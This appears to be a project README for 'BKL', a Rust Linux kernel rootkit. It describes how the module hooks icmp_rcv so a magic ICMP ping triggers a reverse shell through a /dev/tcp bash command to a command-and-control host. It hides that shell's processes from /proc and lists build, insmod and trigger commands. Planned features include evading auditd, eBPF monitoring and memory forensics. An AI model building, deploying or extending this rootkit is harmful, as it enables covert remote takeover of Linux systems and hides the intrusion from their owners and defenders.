# BKL
## Stealthy Linux Rootkit

### Features

How it works:

BKL — LKM rootkit на Rust for linux, который перехватывает входящие ICMP Echo Request ftrace-хуком на `icmp_rcv` (`IPMODIFY`, `SAVE_REGS|RECURSION|IPMODIFY`). Хук выполняется до оригинального обработчика ICMP, поэтому `net.ipv4.icmp_echo_ignore_all=1` не мешает срабатыванию: ядро может не отвечать на ping echo, но trigger всё равно обрабатывается. Условие срабатывания - `type=8`, `code=0`, `id=0x1955`, `checksum=0x1929` и `seq=0x14XX`, где младший байт `XX` — код action. После dispatch (и при совпадении, и без него) хук вызывает оригинальный `icmp_rcv`. Последние 2 байта payload — pad, которым отправитель подгоняет checksum под `0x1929`; хук отрезает pad и передаёт оставшиеся data в `action::dispatch`.

Сейчас реализован только action `0x01 RevShell`: payload содержит IPv4 (4 байта, big-endian) и опциональный port (u16 BE, по умолчанию 8081). Ядро через `call_usermodehelper` (`GFP_ATOMIC`, `UMH_NO_WAIT`) запускает `bash -c 'bash -i >& /dev/tcp/<ip-u32>/<port> 0>&1'`. В `on_init` PID созданного шелла добавляется в `state::HIDDEN`, а tracepoint `sched_process_fork` добавляет туда его детей; хук `__x64_sys_getdents64` фильтрует скрытые PID из `/proc`. Неэкспортируемые символы (`icmp_rcv`, `__x64_sys_getdents64`, `__tracepoint_sched_process_fork`, `__module_text_address`) резолвятся через `kallsyms_lookup_name`, адрес которого находится kprobe-трюком. Константы: `src/config.rs` (общий файл для модуля и `tools`), а `tools` собирает ICMP-пакет с pad и отправляет его raw-сокетом.

Full progress: [CHANGELOG.md](CHANGELOG.md)

### Supported kernels

| ker. version | distro | status |
|---|---|---|
| 6.8.0-155-generic | Ubuntu 24.04 | OK [rustc 1.75.0] |
| 6.8.0-31-generic | Ubuntu 24.04 | OK [rustc 1.75.0] |
| 6.11.0-29-generic | Ubuntu 24.10 | OK [rustc 1.80.1] |
| 6.11.* | Fedora 41 | OK [rustc 1.80.1] |
| 6.12.117+deb13-amd64 | Debian 13 | (no CONFIG_RUST - use `no_rfl` branch) |
| 6.17.0-14-generic | Ubuntu 25.10 | OK [rustc 1.82.0] |
| 7.0.0-14-generic | Ubuntu 26.04 | OK [rustc 1.91.1] |
| 5.x | - | (no Rust support before 6.1) |

### Build & Deploy

check kernel:
```bash
uname -r
grep -E 'CONFIG_RUST=|CONFIG_RUSTC_VERSION_TEXT|CONFIG_MODVERSIONS' /boot/config-$(uname -r)
```

install dependencies
```bash
sudo apt update
sudo apt install -y linux-headers-$(uname -r) linux-lib-rust-$(uname -r) rustc
```
- assert `/usr/bin/rustc --version` == `CONFIG_RUSTC_VERSION_TEXT`


(Optional) regenerate bindings (needs bindgen + libclang):
```bash
make bindings
```

build module:
```bash
make clean
make build
```

build tools:
```bash
make tools
```

deploy / test:
```bash
sudo make insmod
sudo dmesg | tail
# listener on port 8081 on command server, then:
sudo ./build/tools/release/tools <dst_ip> revshell <c2_ip> <port>
sudo rmmod bkl
```

### Hooked

ftrace IPMODIFY (SAVE_REGS|RECURSION|IPMODIFY):
```text
icmp_rcv              -> hook_icmp_rcv     trigger: linear skb, type=8 code=0 id=0x1955 checksum=0x1929 seq=0x14XX
                                            payload: data + 2B checksum pad (pad stripped by hook)
                                            action 0x01 revshell: IPv4 u32 + port u16 BE (opt. 8081)
__x64_sys_getdents64  -> hook_getdents64   filter hidden pids (linux_dirent64)
```

tracepoint (tracepoint_probe_register):
```text
__tracepoint_sched_process_fork -> on_fork  hidden parent -> state::add(child pid/tgid)
```

kprobe (resolve only, not hook):
```text
kallsyms_lookup_name  -> kp.addr -> resolve_sym()
```

call_usermodehelper callbacks:
```text
on_init  -> state::add(current pid)          hide spawned shell
cleanup  -> kfree(info->data)                free argv/envp/cmd block
```

planned hooks(check CHANGELOG):
```text
auditd:   audit_log_start (early filter by current)
          netlink_unicast (drop audit msgs by pid=/socket inode)
eBPF:     bpf_ringbuf_output, bpf_ringbuf_reserve, bpf_ringbuf_submit,
          perf_event_output, perf_trace_run_bpf_submit,
          bpf_map_lookup_elem, bpf_map_update_elem, bpf_iter_run_prog,
          bpf_seq_write, bpf_seq_printf, __bpf_prog_run
stealth:  sched_process_exit (cleanup hidden pid), /proc/<pid>, /proc/modules,
          klogctl, memory dumps (LiME)
```

### Compatibility

- Build args:
```bash
--cfg rfl_new_api # for module! difference in KERNEL_RELEASE >= 6.17
--cfg kmalloc_noprof # if there's __kmalloc_noprof in $(KDIR)/include/linux/slab.h 
```
